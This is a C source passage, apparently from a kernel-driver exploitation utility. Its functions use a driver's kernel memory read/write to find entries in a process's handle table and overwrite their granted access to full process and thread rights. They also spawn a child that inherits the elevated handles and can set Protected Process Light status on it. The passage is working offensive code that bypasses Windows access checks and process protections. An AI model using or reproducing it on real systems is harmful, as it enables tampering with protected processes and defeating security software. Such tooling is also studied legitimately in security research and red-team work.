            L1 + (((Index >> 8) & 0x1FF) * sizeof(ULONG_PTR)), // Matches the 8‑bit‑leaf / 9‑bit‑mid layout of Win10/11 x64 handle tables.
            &L2,
            sizeof(L2)))
        {
            return 0;
        }

        return L2 + ((Index & 0xFF) * sizeof(HANDLE_TABLE_ENTRY));
    }
    }

    return 0;
}

/*
*
* KDUControlHandleAccess
*
* Purpose:
*
* Modify an existing handle's access rights
*
*/
BOOL KDUControlHandleAccess(
    _In_ PKDU_CONTEXT Context,
    _In_ ULONG_PTR ProcessId,
    _In_ HANDLE HandleValue,
    _In_ ACCESS_MASK NewAccessMask,
    _Inout_opt_ ULONG_PTR* ProcessHandleTable) // save process handle table for next handle manipulation
{
    BOOL       bResult = FALSE, bReusedTable = FALSE, bInitFailed = TRUE;
    NTSTATUS   ntStatus;
    ULONG      accessWord;
    ULONG_PTR  ProcessObject = 0, HandleTable = 0, HandleEntry = 0;
    HANDLE     hProcess = NULL;
    CLIENT_ID  clientId;
    OBJECT_ATTRIBUTES obja;
    KDU_EPROCESS_OFFSETS offsets;

    FUNCTION_ENTER_MSG(__FUNCTION__);

    RtlSecureZeroMemory(&offsets, sizeof(offsets));

    do {
        if (NewAccessMask & ~0x01FFFFFFUL) {
            supPrintfEvent(kduEventError, "[!] Invalid handle access mask\r\n");
            break;
        }

        if (!KDUVerifyProviderCallbacksForPsPatch(Context)) {
            supPrintfEvent(kduEventError,
                "[!] Provider does not support required callbacks for handle access control\r\n");
            break;
        }

        if (!KDUGetEprocessOffsets(Context->NtBuildNumber, &offsets) ||
            offsets.ObjectTableOffset == 0)
        {
            supPrintfEvent(kduEventError,
                "[!] Unsupported WinNT version\r\n");
            break;
        }

        bInitFailed = FALSE;

    } while (FALSE);

    if (bInitFailed) {
        FUNCTION_LEAVE_MSG(__FUNCTION__);
        return FALSE;
    }

    InitializeObjectAttributes(&obja, NULL, 0, 0, 0);
    clientId.UniqueProcess = (HANDLE)ProcessId;
    clientId.UniqueThread = NULL;

    // check if previous HandleTable can be used again
    if (ProcessHandleTable != nullptr && *ProcessHandleTable != 0) {
        HandleTable = *ProcessHandleTable; // reusing table
        bReusedTable = TRUE;
    }
    else { // HandleTable of current process must be retrieved
        ntStatus = NtOpenProcess(&hProcess, PROCESS_QUERY_LIMITED_INFORMATION,
            &obja, &clientId);

        if (NT_SUCCESS(ntStatus)) {
            printf_s("[+] Process with PID %llu opened (PROCESS_QUERY_LIMITED_INFORMATION)\r\n", ProcessId);

            if (supQueryObjectFromHandle(hProcess, &ProcessObject) && (ProcessObject != 0)) {
                printf_s("[+] Process object (EPROCESS) found, 0x%llX\r\n", ProcessObject);

                // read the ObjectTable pointer from the EPROCESS structure
                if (Context->Provider->Callbacks.ReadKernelVM(Context->DeviceHandle,
                    EPROCESS_TO_OBJECT_TABLE(ProcessObject, offsets.ObjectTableOffset),
                    &HandleTable,
                    sizeof(ULONG_PTR)))
                {
                    printf_s("[+] ObjectTable pointer read: 0x%llX", HandleTable);
                    if (ProcessHandleTable != nullptr) {
                        *ProcessHandleTable = HandleTable; // save HandleTable for next call
                        printf_s(" and saved for next call");
                    }
                    printf_s("\r\n");
                }
                else {
                    supPrintfEvent(kduEventError,
                        "[!] Cannot read ObjectTable pointer\r\n");
                }
            }
            else {
                supPrintfEvent(kduEventError,
                    "[!] Cannot query process object\r\n");
            }
            NtClose(hProcess);
        }
        else {
            supShowHardError("[!] Cannot open target process", ntStatus);
        }
    }

    // check if the HandleTable was found
    if (HandleTable != 0) {

        // parse the layer type
        HandleEntry = LookupHandleEntry(Context, HandleTable, HandleValue, offsets);
        if (HandleEntry != 0) {
            printf_s("[+] HandleEntry pointer read: 0x%llX", HandleEntry);
            if (bReusedTable) {
                printf_s(" via cached ObjectTable 0x%llX", HandleTable);
            }
            printf_s("\r\n");

            // read the current access rights from the HandleTableEntry
            HANDLE_TABLE_ENTRY entry = { 0 };
            if (Context->Provider->Callbacks.ReadKernelVM(Context->DeviceHandle,
                HandleEntry,
                &entry,
                sizeof(entry)))
            {
                printf_s("[+] Current Handle access rights: 0x%lX\r\n", entry.GrantedAccess);

                // only overwrite the 25-bit access mask
                accessWord = (entry.GrantedAccess & ~0x01FFFFFFUL) | NewAccessMask;

                // modify the access rights
                bResult = Context->Provider->Callbacks.WriteKernelVM(
                    Context->DeviceHandle,
                    HandleEntry + offsetof(HANDLE_TABLE_ENTRY, GrantedAccess),
                    &accessWord,
                    sizeof(ULONG)
                );

                if (bResult) { // and verify
                    printf_s("[+] Handle access rights modified successfully.\r\n");
                    if (Context->Provider->Callbacks.ReadKernelVM(Context->DeviceHandle,
                        HandleEntry,
                        &entry,
                        sizeof(entry)))
                    {
                        // compare the masked access bits only
                        if ((entry.GrantedAccess & 0x01FFFFFFUL) == NewAccessMask) {
                            printf_s("[+] Verified: Handle access rights updated to 0x%lX.\r\n", entry.GrantedAccess);
                        }
                        else {
                            bResult = FALSE; // reset to false
                            supPrintfEvent(kduEventError,
                                "[!] Verification failed: Handle access rights are 0x%lX, expected 0x%lX.\r\n", entry.GrantedAccess, NewAccessMask);
                        }
                    }
                    else {
                        bResult = FALSE;
                        supPrintfEvent(kduEventError,
                            "[!] Failed to read back HandleTableEntry after modification\r\n");
                    }
                }
                else {
                    supPrintfEvent(kduEventError,
                        "[!] Failed to modify handle access rights\r\n");
                }
            }
            else {
                supPrintfEvent(kduEventError,
                    "[!] Cannot read HandleTableEntry\r\n");
            }
        }
        else {
            supPrintfEvent(kduEventError,
                "[!] Cannot read HandleTableEntry\r\n");
        }
    }
    else {
        supPrintfEvent(kduEventError,
            "[!] HandleTable pointer is NULL\r\n");
        return FALSE;
    }

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return bResult;
}

/*
*
* KDUSetHandleInheritable
*
* Purpose:
*
* Marks an existing Windows handle as inheritable
*
*/
BOOL KDUSetHandleInheritable(
    _In_ HANDLE hHandle)
{
    DWORD flags = 0;
    if (!GetHandleInformation(hHandle, &flags)) {
        printf_s("[!] GetHandleInformation failed. Error: %lu\r\n", GetLastError());
        return FALSE; // safe exit instead of undefined continuation
    }
    if (flags & HANDLE_FLAG_INHERIT) { // already inheritable
        printf_s("[+] Ok: The handle %p is already inheritable.\r\n", hHandle);
        return TRUE;
    }
    if (!SetHandleInformation(hHandle, HANDLE_FLAG_INHERIT, HANDLE_FLAG_INHERIT)) {
        printf_s("[!] SetHandleInformation failed. Error: %lu\r\n", GetLastError());
        return FALSE;
    }
    printf_s("[+] Success: Set HANDLE_FLAG_INHERIT on the handle %p.\r\n", hHandle);
    return TRUE;
}

/*
*
* KDUSetAccessRights
*
* Purpose:
*
* Orchestrator for the handle's access rights modification
*
*/
BOOL KDUSetAccessRights(
    _In_ PKDU_CONTEXT Context,
    _In_ HANDLE hHandle,
    _In_ ACCESS_MASK accessMask,
    _Inout_opt_ ULONG_PTR* ProcessHandleTable)
{
    unsigned char buf[sizeof(OBJECT_BASIC_INFORMATION)] = {};
    ULONG returnLength;

    NTSTATUS status = NtQueryObject(hHandle, ObjectBasicInformation, buf, sizeof(buf), &returnLength);
    if (status == STATUS_SUCCESS) {
        POBJECT_BASIC_INFORMATION pBasicInfo = (POBJECT_BASIC_INFORMATION)buf;
        if ((pBasicInfo->GrantedAccess & accessMask) == accessMask) {
            printf_s("[+] Ok: The handle %p already has the required rights 0x%lX to the target process.\r\n", hHandle, accessMask);
            return TRUE;
        }
        else {
            printf_s("[-] Warning: Handle %p only has access rights: 0x%lX. Attempting to modify...\r\n", hHandle, pBasicInfo->GrantedAccess);

            // attempt to modify the handle's access rights using KDUControlHandleAccess
            return KDUControlHandleAccess(Context, GetCurrentProcessId(), hHandle, accessMask, ProcessHandleTable);
        }
    }
    else {
        printf_s("[!] Failed to query handle information with status: 0x%lX\r\n", status);
        return FALSE;
    }
}

BOOL KDUOpenAndPatchThreads(
    _In_ KDU_CONTEXT* Context,
    _In_ ULONG_PTR TargetProcessId,
    _Inout_opt_ ULONG_PTR* ProcessHandleTable,
    _Outptr_result_buffer_all_maybenull_(*ThreadHandleCount) HANDLE** ThreadHandles,
    _Out_ ULONG* ThreadHandleCount)
{
    DWORD_PTR targetTid;
    ULONG threadCount = 0, err = 0;
    HANDLE hThread;
    HANDLE* handles = NULL;
    PVOID procBuffer;
    PSYSTEM_PROCESS_INFORMATION pCurrentProcess;
    BOOL critError = FALSE;

    *ThreadHandles = NULL;
    *ThreadHandleCount = 0;

    procBuffer = supGetSystemInfo(SystemProcessInformation);
    if (!procBuffer) {
        supPrintfEvent(kduEventError, "Cannot allocate process list\r\n");
        return FALSE;
    }

    // traverse the system information structures to find TargetProcessId
    pCurrentProcess = (PSYSTEM_PROCESS_INFORMATION)procBuffer;
    threadCount = 0;
    err = 0;

    while (TRUE) {
        // check if this entry matches the target process
        if ((ULONG_PTR)pCurrentProcess->UniqueProcessId == TargetProcessId) {
            printf_s("[+] Found target process %llu, traversing its %lu threads...\r\n", TargetProcessId, pCurrentProcess->ThreadCount);

            if (pCurrentProcess->ThreadCount != 0) {
                handles = (HANDLE*)supHeapAlloc((SIZE_T)pCurrentProcess->ThreadCount * sizeof(HANDLE));
                if (handles == NULL) {
                    supPrintfEvent(kduEventError, "[!] Cannot allocate thread handle list\r\n");
                    supHeapFree(procBuffer);
                    return FALSE;
                }
            }

            // iterate through all threads of this process, open and patch them
            for (ULONG i = 0; i < pCurrentProcess->ThreadCount; i++) {
                targetTid = (DWORD_PTR)pCurrentProcess->Threads[i].ClientId.UniqueThread;

                hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, (DWORD)targetTid);
                if (hThread == NULL) {
                    // first fallback: Query limited info
                    hThread = OpenThread(THREAD_QUERY_LIMITED_INFORMATION, FALSE, (DWORD)targetTid);
                }

                if (hThread == NULL) {
                    printf_s("[!] Failed to open thread with TID %lu. Error: %lu\r\n", (DWORD)targetTid, GetLastError());
                    err++;
                    continue;
                }

                // finally patch the found thread
                if (KDUSetHandleInheritable(hThread)) {
                    if (KDUSetAccessRights(Context, hThread, THREAD_ALL_ACCESS, ProcessHandleTable)) {
                        printf_s("[+] Thread handle %p (TID: %lu) set to THREAD_ALL_ACCESS and inheritable.\r\n", hThread, (DWORD)targetTid);
                        handles[threadCount++] = hThread;
                    }
                    else {
                        printf_s("[!] Failed to set thread handle %p to THREAD_ALL_ACCESS.\r\n", hThread);
                        CloseHandle(hThread);
                        critError = TRUE;
                        err++;
                        break; // erroring on SetAccessRights sometimes creates a bsod when continung -> stop processing further threads
                    }
                }
                else {
                    printf_s("[!] Failed to set thread handle %p as inheritable.\r\n", hThread);
                    CloseHandle(hThread);
                    err++;
                }
            }

            *ThreadHandles = handles;
            *ThreadHandleCount = threadCount;

            // target process found and processed, returning from the function
            supHeapFree(procBuffer);
            if (critError) {
                printf_s("[!] Critical error encountered while processing threads of process %llu. May missed some threads.\r\n", TargetProcessId);
            }
            else if (err > 0) {
                printf_s("[-] Warning: Continuing despite having %i erroneous thread handle(s) out of %i in %llu.\r\n", err, threadCount, TargetProcessId);
            }
            else {
                printf_s("[+] Success: Opened and patched all %lu thread handle(s) in %llu.\r\n", threadCount, TargetProcessId);
            }
            return (err == 0 && !critError);
        }

        // move to the next process entry or exit if it's the last one
        if (pCurrentProcess->NextEntryDelta == 0) {
            break;
        }
        pCurrentProcess = (PSYSTEM_PROCESS_INFORMATION)((PBYTE)pCurrentProcess + pCurrentProcess->NextEntryDelta);
    }

    // target process not found -> return FALSE
    supHeapFree(procBuffer);
    supPrintfEvent(kduEventError,
        "[!] Target process %llu not found to open and patch threads.\r\n", TargetProcessId);
    return FALSE;
}

/*
* KDURunCommandInheritee
*
* Purpose:
*
* Open handles and start a process which will inherit these handles
*
*/
BOOL KDURunCommandInheritee(
    _In_ PKDU_CONTEXT Context,
    _In_ LPWSTR CommandLine,
    _In_ ULONG_PTR TargetProcessId,
    _In_ BOOL OpenThreads,
    _In_ ULONG_PTR PPLsigner)
{
    BOOL processCreated;
    ULONG createError;
    ULONG threadHandleCount = 0;

    // try to open the target process directly with PROCESS_ALL_ACCESS
    HANDLE hTargetProc;
    HANDLE* threadHandles = NULL;

    hTargetProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, (DWORD)TargetProcessId);
    if (hTargetProc == NULL) {

        // fallback to PROCESS_QUERY_LIMITED_INFORMATION
        hTargetProc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, (DWORD)TargetProcessId);
        if (hTargetProc == NULL) {

            // fallback to KDUOpenProcess when user-mode cannot open target proc
            printf_s("[-] Target process %llu cannot be opened via user-mode, fallback to KDUOpenProcess()\r\n", TargetProcessId);

            if (!KDUVerifyProviderCallbacksForOpenProcess(Context)) {
                supPrintfEvent(kduEventError, "[!] Abort: selected provider does not support arbitrary process handle acquisition.\r\n");
                return FALSE;
            }
            if (!KDUOpenProcess(Context, (HANDLE)TargetProcessId, PROCESS_ALL_ACCESS, &hTargetProc) || hTargetProc == NULL) {
                printf_s("[!] Failed to open target process %llu via user- and kernel-mode.\r\n", TargetProcessId);
                return FALSE;
            }
            printf_s("[+] Opened target process %llu via KDUOpenProcess and got hProc %p\r\n", TargetProcessId, hTargetProc);
        }
        else {
            printf_s("[+] Opened target process %llu with PROCESS_QUERY_LIMITED_INFORMATION and got hProc %p\r\n", TargetProcessId, hTargetProc);
        }
    }
    else {
        printf_s("[+] Opened target process %llu with PROCESS_ALL_ACCESS and got hProc %p\r\n", TargetProcessId, hTargetProc);
    }

    // check if handle is inheritable, if not, set it to be inheritable
    if (!KDUSetHandleInheritable(hTargetProc)) {
        supPrintfEvent(kduEventError,
            "[!] Not continuing due to failure in setting handle inheritance.\r\n");
        CloseHandle(hTargetProc);
        return FALSE;
    }

    ULONG_PTR ProcessHandleTable = 0; // save for later patches, if needed

    // check if handle has PROCESS_FULL_ACCESS rights (requesting FULL_ACCESS may still lead to stripped access)
    if (!KDUSetAccessRights(Context, hTargetProc, PROCESS_ALL_ACCESS, &ProcessHandleTable)) {
        supPrintfEvent(kduEventError,
            "[!] Not continuing due to failure in setting handle access rights.\r\n");
        CloseHandle(hTargetProc);
        return FALSE;
    }

    // open all process threads if requested, set them to be inheritable and patch to THREAD_ALL_ACCESS
    if (OpenThreads) {
        printf_s("[+] Opening all threads of target process %llu...\r\n", TargetProcessId);

        if (!KDUOpenAndPatchThreads(Context, TargetProcessId, &ProcessHandleTable,
            &threadHandles, &threadHandleCount))
        {
            printf_s("[!] Continuing despite not being able to open and patch threads...\r\n");
        }
    }

    STARTUPINFO si;
    PROCESS_INFORMATION pi;

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

    // check if process can be started (no PPL) or created suspended to patch PPL
    DWORD creationOptions;
    PS_PROTECTED_TYPE PPLtype = PsProtectedTypeNone;
    if (PPLsigner > 0) {
        wprintf_s(L"[+] Creating suspended Process '%s'\r\n", CommandLine);
        PPLtype = PsProtectedTypeProtectedLight; // something kills the proc when signer > 0 but type = 0
        creationOptions = CREATE_SUSPENDED;
    }
    else {
        wprintf_s(L"[+] Creating Process '%s'\r\n", CommandLine);
        creationOptions = NULL;
    }

    processCreated = CreateProcess(
        NULL,               // No module name (use command line)
        CommandLine,        // Command line
        NULL,               // Process handle not inheritable
        NULL,               // Thread handle not inheritable
        TRUE,               // Do inherit inheritable handles
        creationOptions,    // according to given PPL, see above
        NULL,               // Use parent's environment block
        NULL,               // Use parent's starting directory 
        &si,                // Pointer to STARTUPINFO structure
        &pi);               // Pointer to PROCESS_INFORMATION structure

    createError = processCreated ? ERROR_SUCCESS : GetLastError();
    CloseHandle(hTargetProc);

    if (threadHandles != NULL) {
        for (ULONG i = 0; i < threadHandleCount; i++) {
            CloseHandle(threadHandles[i]);
        }
#pragma warning(push)
#pragma warning(suppress: 6001)
        supHeapFree(threadHandles);
#pragma warning(pop)
    }

    if (!processCreated) {
        supShowWin32Error("[!] Failed to create process", createError);
        return FALSE;
    }
    printf_s("[+] Created Process with PID %lu\r\n", pi.dwProcessId);

    if (PPLsigner >= PS_PROTECTED_SIGNER::PsProtectedSignerMax) {
        PPLsigner = PS_PROTECTED_SIGNER::PsProtectedSignerMax;
        printf_s("[!] Capped the PPL level at %llu\r\n", PPLsigner);
    }

    if (PPLsigner > 0) {
        printf_s("[+] Attempting to set process as PPL with signer %llu and type %i\r\n", PPLsigner, PPLtype);
        PROTECTION_INFO protInfo = {};
        protInfo.ProtType = PPLProtection;
        protInfo.Protection.PsProtection.Signer = (PS_PROTECTED_SIGNER)PPLsigner;
        protInfo.Protection.PsProtection.Type = PPLtype;

        // patch PPL
        if (!KDUControlProcessProtections(Context, pi.dwProcessId, &protInfo)) {
            supShowWin32Error("[!] Failed to set process as PPL", GetLastError());
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return FALSE;
        }

        // and resume process
        DWORD dwThreadResumeCount = 0;
        dwThreadResumeCount = ResumeThread(pi.hThread);
        if (dwThreadResumeCount != 1) {
            supPrintfEvent(kduEventError,
                "[!] Failed to resume process: %lu | 0x%lX\r\n", dwThreadResumeCount, GetLastError());
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return FALSE;
        }
    }

    // wait until child process exits
    WaitForSingleObject(pi.hProcess, INFINITE);

    // close process and thread handles
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    return TRUE;
}
